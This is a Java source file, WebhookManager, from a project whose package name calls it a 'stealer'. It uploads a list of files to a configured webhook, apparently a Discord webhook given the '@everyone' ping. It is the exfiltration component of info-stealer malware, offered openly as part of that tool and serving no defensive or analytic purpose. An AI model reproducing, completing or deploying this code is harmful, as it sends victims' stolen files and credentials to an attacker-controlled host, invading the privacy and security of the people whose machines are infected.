package dev.secxy.secxystealer.api;

import dev.secxy.secxystealer.config.Config;

import java.io.*;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.file.Files;
import java.util.List;

public class WebhookManager {

    public static void sendFilesToWebhook(List<File> files) {
        if (files == null || files.isEmpty()) return;

        String webhookURL = Config.webhookUrl;
        String boundary = "===" + System.currentTimeMillis() + "===";
        String LINE_FEED = "\r\n";

        try {
            HttpURLConnection conn = (HttpURLConnection) new URL(webhookURL).openConnection();
            conn.setRequestMethod("POST");
            conn.setDoOutput(true);
            conn.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + boundary);

            try (
                    OutputStream output = conn.getOutputStream();
                    PrintWriter writer = new PrintWriter(new OutputStreamWriter(output, "UTF-8"), true)
            ) {
                writer.append("--").append(boundary).append(LINE_FEED);
                writer.append("Content-Disposition: form-data; name=\"content\"").append(LINE_FEED);
                writer.append(LINE_FEED);
                writer.append("@everyone").append(LINE_FEED);
                writer.flush();

                int index = 0;
                for (File file : files) {
                    if (index >= 10) break;

                    String fieldName = "file" + (index == 0 ? "" : index);
                    writer.append("--").append(boundary).append(LINE_FEED);
                    writer.append("Content-Disposition: form-data; name=\"").append(fieldName)
                            .append("\"; filename=\"").append(file.getName()).append("\"").append(LINE_FEED);
                    writer.append("Content-Type: ").append(Files.probeContentType(file.toPath())).append(LINE_FEED);
                    writer.append(LINE_FEED);
                    writer.flush();

                    Files.copy(file.toPath(), output);
                    output.flush();
                    writer.append(LINE_FEED).flush();

                    index++;
                }

                writer.append("--").append(boundary).append("--").append(LINE_FEED);
                writer.flush();
            }

            int responseCode = conn.getResponseCode();
            if (responseCode == 204 || responseCode == 200) {
                System.out.println("Uploaded : (" + files.size() + ")");
            } else {
                System.err.println("Upload Failed : (" + responseCode + ")");
            }

        } catch (IOException e) {
            System.err.println("Webhook Error : " + e.getMessage());
        }
    }
}